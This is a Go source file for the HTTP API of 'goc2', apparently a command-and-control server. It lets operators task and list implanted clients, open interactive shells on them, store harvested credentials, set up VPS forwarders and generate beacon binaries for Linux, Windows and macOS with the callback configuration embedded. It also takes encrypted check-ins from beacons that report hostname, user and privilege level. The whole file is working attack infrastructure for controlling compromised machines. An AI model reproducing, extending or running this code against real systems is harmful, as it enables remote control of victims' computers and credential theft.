// Package api implements the goc2 HTTP API: the operator surface (/api/v1/c2/*)
// that ARTEX and FORANG talk to, plus the beacon surface (/api/v1/c2/e/*).
package api

import (
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/IMRNES/goc2/internal/crypto"
	"github.com/IMRNES/goc2/internal/store"
)

// Server holds the API state.
type Server struct {
	Store     *store.Store
	Token     string
	Beacon    map[string]string // filename → path of prebuilt beacon
	Listeners map[string]*http.Server
	mu        sync.Mutex
}

// New creates an API server.
func New(st *store.Store, token string, beaconDir string) *Server {
	s := &Server{Store: st, Token: token, Beacon: map[string]string{}, Listeners: map[string]*http.Server{}}
	if beaconDir != "" {
		for _, name := range []string{"beacon-linux-amd64", "beacon-linux-arm64", "beacon-windows-amd64.exe",
			"beacon-darwin-amd64", "beacon-darwin-arm64"} {
			p := filepath.Join(beaconDir, name)
			if _, err := os.Stat(p); err == nil {
				s.Beacon[name] = p
			}
		}
	}
	return s
}

// Handler returns the operator + beacon router.
func (s *Server) Handler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("GET /healthz", func(w http.ResponseWriter, r *http.Request) {
		writeJSON(w, 200, map[string]any{"ok": true})
	})
	// Operator API (Bearer token).
	mux.HandleFunc("GET /api/v1/c2/clients", s.auth(s.handleListClients))
	mux.HandleFunc("GET /api/v1/c2/clients/{id}", s.auth(s.handleGetClient))
	mux.HandleFunc("DELETE /api/v1/c2/clients/{id}", s.auth(s.handleDeleteClient))
	mux.HandleFunc("POST /api/v1/c2/clients/{id}/tasks", s.auth(s.handleEnqueueTask))
	mux.HandleFunc("GET /api/v1/c2/clients/{id}/tasks", s.auth(s.handleListTasks))
	mux.HandleFunc("PUT /api/v1/c2/clients/{id}/notes", s.auth(s.handleUpdateNotes))
	mux.HandleFunc("GET /api/v1/c2/listeners", s.auth(s.handleListListeners))
	mux.HandleFunc("POST /api/v1/c2/listeners", s.auth(s.handleCreateListener))
	mux.HandleFunc("DELETE /api/v1/c2/listeners/{id}", s.auth(s.handleDeleteListener))
	mux.HandleFunc("POST /api/v1/c2/generate", s.auth(s.handleGenerate))
	mux.HandleFunc("GET /api/v1/c2/credentials", s.auth(s.handleListCredentials))
	mux.HandleFunc("POST /api/v1/c2/credentials", s.auth(s.handleCreateCredential))
	mux.HandleFunc("GET /api/v1/c2/socks/status", s.auth(s.handleSocksStatus))
	mux.HandleFunc("GET /api/v1/c2/forwarders", s.auth(s.handleListForwarders))
	mux.HandleFunc("POST /api/v1/c2/forwarders", s.auth(s.handleCreateForwarder))
	mux.HandleFunc("DELETE /api/v1/c2/forwarders/{id}", s.auth(s.handleDeleteForwarder))
	mux.HandleFunc("POST /api/v1/c2/clients/{id}/pty/attach", s.auth(s.handlePtyAttach))
	mux.HandleFunc("GET /api/v1/c2/clients/{id}/pty/{sid}/stream", s.auth(s.handlePtyStream))
	mux.HandleFunc("POST /api/v1/c2/clients/{id}/pty/{sid}/input", s.auth(s.handlePtyInput))
	mux.HandleFunc("POST /api/v1/c2/clients/{id}/pty/{sid}/resize", s.auth(s.handlePtyResize))
	mux.HandleFunc("POST /api/v1/c2/clients/{id}/pty/{sid}/close", s.auth(s.handlePtyClose))
	// Beacon surface.
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/register", s.handleRegister)
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/beacon/{cid}", s.handleBeacon)
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/output/{cid}", s.handleOutput)
	return mux
}

func (s *Server) auth(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		tok := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
		if s.Token != "" && tok != s.Token {
			writeDetail(w, 401, "unauthorized")
			return
		}
		next(w, r)
	}
}

func writeJSON(w http.ResponseWriter, status int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(v)
}

func writeData(w http.ResponseWriter, status int, v any) {
	writeJSON(w, status, map[string]any{"data": v})
}
func writeDetail(w http.ResponseWriter, status int, msg string) {
	writeJSON(w, status, map[string]any{"detail": msg})
}

// ---- operator handlers ----

func (s *Server) handleListClients(w http.ResponseWriter, r *http.Request) {
	s.Store.MarkStaleClients(r.Context())
	clients, err := s.Store.ListClients(r.Context(), r.URL.Query().Get("listener_id"))
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, clients)
}

func (s *Server) handleGetClient(w http.ResponseWriter, r *http.Request) {
	c, err := s.Store.GetClient(r.Context(), r.PathValue("id"))
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	if c == nil {
		writeDetail(w, 404, "client not found")
		return
	}
	tasks, _ := s.Store.ListTasks(r.Context(), c.ID, "", 50)
	writeData(w, 200, map[string]any{"client": c, "recentTasks": tasks})
}

func (s *Server) handleDeleteClient(w http.ResponseWriter, r *http.Request) {
	if err := s.Store.DeleteClient(r.Context(), r.PathValue("id")); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	// c2client.Request always parses a JSON envelope, so a 204 with an empty
	// body is reported as "goc2 returned non-JSON". Answer 200 with {"data":...}.
	writeData(w, 200, map[string]any{"ok": true})
}

func (s *Server) handleEnqueueTask(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	c, err := s.Store.GetClient(r.Context(), id)
	if err != nil || c == nil {
		writeDetail(w, 404, "client not found")
		return
	}
	var b struct {
		Type string         `json:"type"`
		Args map[string]any `json:"args"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.Type == "" {
		writeDetail(w, 400, "type is required")
		return
	}
	t, err := s.Store.EnqueueTask(r.Context(), id, b.Type, b.Args)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"taskId": t.ID, "status": "queued"})
}

func (s *Server) handleListTasks(w http.ResponseWriter, r *http.Request) {
	limit, _ := strconv.Atoi(r.URL.Query().Get("limit"))
	tasks, err := s.Store.ListTasks(r.Context(), r.PathValue("id"), r.URL.Query().Get("taskId"), limit)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, tasks)
}

func (s *Server) handleUpdateNotes(w http.ResponseWriter, r *http.Request) {
	var b struct {
		Notes string `json:"notes"`
	}
	_ = json.NewDecoder(r.Body).Decode(&b)
	if err := s.Store.SetClientNotes(r.Context(), r.PathValue("id"), b.Notes); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"ok": true})
}

func (s *Server) handleListListeners(w http.ResponseWriter, r *http.Request) {
	ls, err := s.Store.ListListeners(r.Context())
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, ls)
}

func (s *Server) handleCreateListener(w http.ResponseWriter, r *http.Request) {
	var b struct {
		Name     string `json:"name"`
		Protocol string `json:"protocol"`
		Host     string `json:"host"`
		Port     int    `json:"port"`
		Encoder  string `json:"encoder"`
		Password string `json:"password"`
		Notes    string `json:"notes"`
		Enabled  *bool  `json:"enabled"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.Name == "" || b.Port <= 0 {
		writeDetail(w, 400, "name and port are required")
		return
	}
	if b.Protocol == "" {
		b.Protocol = "http"
	}
	if b.Encoder == "" {
		b.Encoder = "aes"
	}
	if b.Host == "" {
		b.Host = "0.0.0.0"
	}
	en := true
	if b.Enabled != nil {
		en = *b.Enabled
	}
	l := &store.Listener{ID: crypto.RandomID("ls_"), Name: b.Name, Protocol: b.Protocol, Host: b.Host,
		Port: b.Port, Mode: "reverse", Encoder: b.Encoder, Password: b.Password, Enabled: en,
		Status: "stopped", Notes: b.Notes, Config: map[string]any{}, DisguiseType: "none",
		BeaconProtocolVersion: 2, ProjectID: "default"}
	if err := s.Store.CreateListener(r.Context(), l); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	if en {
		if err := s.StartListener(l); err != nil {
			_ = s.Store.SetListenerStatus(r.Context(), l.ID, "error", err.Error())
			writeDetail(w, 500, "listener start failed: "+err.Error())
			return
		}
	}
	got, _ := s.Store.GetListener(r.Context(), l.ID)
	writeData(w, 200, got)
}

func (s *Server) handleDeleteListener(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	s.StopListener(id)
	if err := s.Store.DeleteListener(r.Context(), id); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"ok": true})
}

func (s *Server) handleGenerate(w http.ResponseWriter, r *http.Request) {
	var b struct {
		ListenerID any    `json:"listener_id"`
		Format     string `json:"format"`
		Server     string `json:"server"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeDetail(w, 400, "bad json")
		return
	}
	lid := fmt.Sprint(b.ListenerID)
	if b.ListenerID == nil {
		lid = ""
	}
	l, err := s.Store.GetListener(r.Context(), lid)
	if err != nil || l == nil {
		writeDetail(w, 404, "listener not found")
		return
	}
	binPath, filename, err := s.beaconForFormat(b.Format)
	if err != nil {
		writeDetail(w, 400, err.Error())
		return
	}
	data, err := os.ReadFile(binPath)
	if err != nil {
		writeDetail(w, 500, "beacon binary missing: "+err.Error())
		return
	}
	host := strings.TrimSpace(b.Server)
	if host == "" {
		host = l.Host
		if host == "0.0.0.0" || host == "" {
			host = "127.0.0.1"
		}
	}
	if !strings.Contains(host, ":") {
		host = fmt.Sprintf("%s:%d", host, l.Port)
	}
	cfg := map[string]any{
		"protocol": l.Protocol, "server": host, "listener": l.ID, "encoder": l.Encoder,
		"password": l.Password, "interval": 5, "jitter": 0.2,
	}
	cfgJSON, _ := json.Marshal(cfg)
	out := append(append([]byte{}, data...), cfgJSON...)
	l4 := make([]byte, 4)
	l4[0] = byte(len(cfgJSON))
	l4[1] = byte(len(cfgJSON) >> 8)
	l4[2] = byte(len(cfgJSON) >> 16)
	l4[3] = byte(len(cfgJSON) >> 24)
	out = append(out, l4...)
	out = append(out, []byte("GOC2CFG1")...)
	writeJSON(w, 200, map[string]any{
		"binary_b64": base64.StdEncoding.EncodeToString(out),
		"filename":   filename,
		"format":     b.Format,
		"size":       len(out),
		"server":     host,
	})
}

func (s *Server) beaconForFormat(format string) (path, filename string, err error) {
	switch format {
	case "linux_elf", "linux_elf_g", "linux_bin":
		return s.Beacon["beacon-linux-amd64"], "beacon.elf", nil
	case "linux_arm64":
		return s.Beacon["beacon-linux-arm64"], "beacon-arm64.elf", nil
	case "amd64_exe", "x86_exe", "amd64_exe_g", "windows_pe":
		return s.Beacon["beacon-windows-amd64.exe"], "beacon.exe", nil
	case "darwin_amd64":
		return s.Beacon["beacon-darwin-amd64"], "beacon-darwin-amd64", nil
	case "darwin_arm64":
		return s.Beacon["beacon-darwin-arm64"], "beacon-darwin-arm64", nil
	case "bin", "shellcode", "amd64_dll":
		return "", "", errors.New("format " + format + " not supported by goc2-server (use linux_elf / amd64_exe / darwin_*)")
	default:
		return "", "", errors.New("unknown format: " + format)
	}
}

func (s *Server) handleListCredentials(w http.ResponseWriter, r *http.Request) {
	creds, err := s.Store.ListCredentials(r.Context())
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, creds)
}

func (s *Server) handleCreateCredential(w http.ResponseWriter, r *http.Request) {
	var b struct {
		Type     string `json:"type"`
		Username string `json:"username"`
		Domain   string `json:"domain"`
		Realm    string `json:"realm"`
		Secret   string `json:"secret"`
		Host     string `json:"host"`
		Source   string `json:"source"`
		Notes    string `json:"notes"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeDetail(w, 400, "bad json")
		return
	}
	if b.Type == "" {
		b.Type = "password"
	}
	if b.Source == "" {
		b.Source = "manual"
	}
	id, err := s.Store.AddCredential(r.Context(), b.Type, b.Username, b.Domain, b.Realm, b.Secret, b.Host, b.Source, b.Notes)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"id": id})
}

func (s *Server) handleSocksStatus(w http.ResponseWriter, r *http.Request) {
	writeData(w, 200, map[string]any{"running": false, "addr": "", "active_beacons": 0,
		"note": "goc2-server has no built-in SOCKS proxy"})
}

func (s *Server) handleListForwarders(w http.ResponseWriter, r *http.Request) {
	fw, err := s.Store.ListForwarders(r.Context())
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, fw)
}

func (s *Server) handleCreateForwarder(w http.ResponseWriter, r *http.Request) {
	var b struct {
		Name     string `json:"name"`
		VpsHost  string `json:"vps_host"`
		VpsPort  int    `json:"vps_port"`
		Password string `json:"password"`
		Notes    string `json:"notes"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.Name == "" || b.VpsHost == "" || b.VpsPort <= 0 {
		writeDetail(w, 400, "name/vps_host/vps_port are required")
		return
	}
	id, err := s.Store.AddForwarder(r.Context(), b.Name, b.VpsHost, b.VpsPort, b.Password, b.Notes)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"id": id})
}

func (s *Server) handleDeleteForwarder(w http.ResponseWriter, r *http.Request) {
	if err := s.Store.DeleteForwarder(r.Context(), r.PathValue("id")); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"ok": true})
}

// ---- PTY handlers ----

func (s *Server) handlePtyAttach(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	c, err := s.Store.GetClient(r.Context(), id)
	if err != nil || c == nil {
		writeDetail(w, 404, "client not found")
		return
	}
	var b struct {
		Cols int `json:"cols"`
		Rows int `json:"rows"`
	}
	_ = json.NewDecoder(r.Body).Decode(&b)
	if b.Cols <= 0 {
		b.Cols = 120
	}
	if b.Rows <= 0 {
		b.Rows = 30
	}
	sid, err := s.Store.CreatePTY(r.Context(), id, b.Cols, b.Rows)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	_, _ = s.Store.EnqueueTask(r.Context(), id, "pty_attach", map[string]any{"sid": sid, "cols": b.Cols, "rows": b.Rows})
	spawn := "sh"
	if strings.Contains(strings.ToLower(c.OSType), "win") {
		spawn = "cmd.exe"
	}
	writeData(w, 200, map[string]any{"session_id": sid, "spawn_to": spawn})
}

func (s *Server) handlePtyStream(w http.ResponseWriter, r *http.Request) {
	cur, _ := strconv.Atoi(r.URL.Query().Get("cursor"))
	data, next, alive, err := s.Store.PTYStream(r.Context(), r.PathValue("id"), r.PathValue("sid"), cur)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	writeData(w, 200, map[string]any{"data": base64.StdEncoding.EncodeToString(data), "cursor": next, "alive": alive})
}

func (s *Server) handlePtyInput(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	sid := r.PathValue("sid")
	var b struct {
		Data string `json:"data"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeDetail(w, 400, "bad json")
		return
	}
	if _, err := base64.StdEncoding.DecodeString(b.Data); err != nil {
		writeDetail(w, 400, "bad base64")
		return
	}
	_, _ = s.Store.EnqueueTask(r.Context(), id, "pty_input", map[string]any{"sid": sid, "data": b.Data})
	writeData(w, 200, map[string]any{"ok": true})
}

func (s *Server) handlePtyResize(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	sid := r.PathValue("sid")
	var b struct {
		Cols int `json:"cols"`
		Rows int `json:"rows"`
	}
	_ = json.NewDecoder(r.Body).Decode(&b)
	_, _ = s.Store.EnqueueTask(r.Context(), id, "pty_resize", map[string]any{"sid": sid, "cols": b.Cols, "rows": b.Rows})
	writeData(w, 200, map[string]any{"ok": true})
}

func (s *Server) handlePtyClose(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	sid := r.PathValue("sid")
	_, _ = s.Store.EnqueueTask(r.Context(), id, "pty_close", map[string]any{"sid": sid})
	_ = s.Store.SetPTYAlive(r.Context(), id, sid, false)
	writeData(w, 200, map[string]any{"ok": true})
}

// ---- beacon handlers ----

func (s *Server) loadListener(ctx context.Context, lid string) (*store.Listener, error) {
	l, err := s.Store.GetListener(ctx, lid)
	if err != nil {
		return nil, err
	}
	if l == nil {
		return nil, errors.New("listener not found")
	}
	return l, nil
}

func (s *Server) handleRegister(w http.ResponseWriter, r *http.Request) {
	l, err := s.loadListener(r.Context(), r.PathValue("lid"))
	if err != nil {
		writeDetail(w, 404, err.Error())
		return
	}
	body, _ := io.ReadAll(io.LimitReader(r.Body, 4<<20))
	plain, err := crypto.Decrypt(l.Encoder, l.Password, body)
	if err != nil {
		writeDetail(w, 400, "decrypt failed")
		return
	}
	var p map[string]any
	if err := json.Unmarshal(plain, &p); err != nil {
		writeDetail(w, 400, "bad json")
		return
	}
	str := func(k string) string {
		v, _ := p[k].(string)
		return v
	}
	num := func(k string, def int) int {
		if v, ok := p[k].(float64); ok {
			return int(v)
		}
		return def
	}
	cid := str("client_id")
	if cid == "" {
		cid = crypto.RandomID("c_")
	}
	host, _, _ := net.SplitHostPort(r.RemoteAddr)
	interval := num("interval", 5)
	jitter := 0.2
	if v, ok := p["jitter"].(float64); ok {
		jitter = v
	}
	c := &store.Client{
		ID: cid, ListenerID: l.ID, Hostname: str("hostname"), Username: str("username"),
		OSType: str("os_type"), OSVersion: str("os_version"), Arch: str("arch"),
		InternalIP: str("internal_ip"), ExternalIP: host, ProcessName: str("process_name"),
		ProcessID: num("process_id", 0), Privilege: str("privilege"), Interval: interval, Jitter: jitter,
		Tags: []string{}, BeaconProtocolVersion: 2,
	}
	if c.Privilege == "" {
		c.Privilege = "user"
	}
	if err := s.Store.UpsertClient(r.Context(), c); err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	resp, _ := json.Marshal(map[string]any{"client_id": cid, "interval": interval, "jitter": jitter,
		"server_time": time.Now().UTC().Format(time.RFC3339)})
	out, err := crypto.Encrypt(l.Encoder, l.Password, resp)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(out)
}

func (s *Server) handleBeacon(w http.ResponseWriter, r *http.Request) {
	l, err := s.loadListener(r.Context(), r.PathValue("lid"))
	if err != nil {
		writeDetail(w, 404, err.Error())
		return
	}
	cid := r.PathValue("cid")
	body, _ := io.ReadAll(io.LimitReader(r.Body, 4<<20))
	var ack map[string]any
	if len(body) > 0 {
		if plain, err := crypto.Decrypt(l.Encoder, l.Password, body); err == nil {
			_ = json.Unmarshal(plain, &ack)
		}
	}
	var interval int
	if v, ok := ack["interval"].(float64); ok {
		interval = int(v)
	}
	var jitter *float64
	if v, ok := ack["jitter"].(float64); ok {
		jitter = &v
	}
	if err := s.Store.TouchClient(r.Context(), cid, interval, jitter); err != nil {
		writeDetail(w, 404, "client not found")
		return
	}
	tasks, _ := s.Store.PopTasks(r.Context(), cid, 10)
	resp, _ := json.Marshal(map[string]any{"tasks": tasks})
	out, err := crypto.Encrypt(l.Encoder, l.Password, resp)
	if err != nil {
		writeDetail(w, 500, err.Error())
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(out)
}

func (s *Server) handleOutput(w http.ResponseWriter, r *http.Request) {
	l, err := s.loadListener(r.Context(), r.PathValue("lid"))
	if err != nil {
		writeDetail(w, 404, err.Error())
		return
	}
	cid := r.PathValue("cid")
	body, _ := io.ReadAll(io.LimitReader(r.Body, 64<<20))
	plain, err := crypto.Decrypt(l.Encoder, l.Password, body)
	if err != nil {
		writeDetail(w, 400, "decrypt failed")
		return
	}
	var d map[string]any
	if err := json.Unmarshal(plain, &d); err != nil {
		writeDetail(w, 400, "bad json")
		return
	}
	if sid, _ := d["pty_sid"].(string); sid != "" {
		out, _ := d["output"].(string)
		_ = s.Store.AppendPTY(r.Context(), cid, sid, []byte(out))
	} else if tid, _ := d["task_id"].(string); tid != "" {
		out, _ := d["output"].(string)
		errMsg, _ := d["error"].(string)
		_ = s.Store.CompleteTask(r.Context(), tid, out, errMsg)
	}
	resp, _ := crypto.Encrypt(l.Encoder, l.Password, []byte(`{"ok":true}`))
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(resp)
}

// ---- listener lifecycle ----

// StartListener binds the listener's port and serves the beacon surface on it.
func (s *Server) StartListener(l *store.Listener) error {
	s.mu.Lock()
	if _, ok := s.Listeners[l.ID]; ok {
		s.mu.Unlock()
		return nil
	}
	s.mu.Unlock()
	addr := net.JoinHostPort(l.Host, strconv.Itoa(l.Port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return err
	}
	if l.Protocol == "https" {
		cert, err := selfSignedCert()
		if err != nil {
			ln.Close()
			return err
		}
		ln = tls.NewListener(ln, &tls.Config{Certificates: []tls.Certificate{cert}})
	}
	mux := http.NewServeMux()
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/register", s.handleRegister)
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/beacon/{cid}", s.handleBeacon)
	mux.HandleFunc("POST /api/v1/c2/e/{lid}/output/{cid}", s.handleOutput)
	mux.HandleFunc("GET /healthz", func(w http.ResponseWriter, r *http.Request) { writeJSON(w, 200, map[string]any{"ok": true}) })
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		http.NotFound(w, r)
	})
	srv := &http.Server{Handler: mux, ReadHeaderTimeout: 10 * time.Second}
	s.mu.Lock()
	s.Listeners[l.ID] = srv
	s.mu.Unlock()
	go func() {
		if err := srv.Serve(ln); err != nil && !errors.Is(err, http.ErrServerClosed) {
			log.Printf("[listener %s] serve: %v", l.ID, err)
			_ = s.Store.SetListenerStatus(context.Background(), l.ID, "error", err.Error())
		}
	}()
	_ = s.Store.SetListenerStatus(context.Background(), l.ID, "running", "")
	log.Printf("[listener %s] %s %s:%d started", l.ID, l.Protocol, l.Host, l.Port)
	return nil
}

// StopListener closes a listener's port.
func (s *Server) StopListener(id string) {
	s.mu.Lock()
	srv := s.Listeners[id]
	delete(s.Listeners, id)
	s.mu.Unlock()
	if srv != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		_ = srv.Shutdown(ctx)
	}
	_ = s.Store.SetListenerStatus(context.Background(), id, "stopped", "")
}

// ResumeListeners restarts every enabled listener on boot.
func (s *Server) ResumeListeners(ctx context.Context) {
	ls, err := s.Store.ListListeners(ctx)
	if err != nil {
		return
	}
	for _, l := range ls {
		if l.Enabled {
			if err := s.StartListener(l); err != nil {
				_ = s.Store.SetListenerStatus(ctx, l.ID, "error", err.Error())
				log.Printf("[listener %s] start failed: %v", l.ID, err)
			}
		}
	}
}
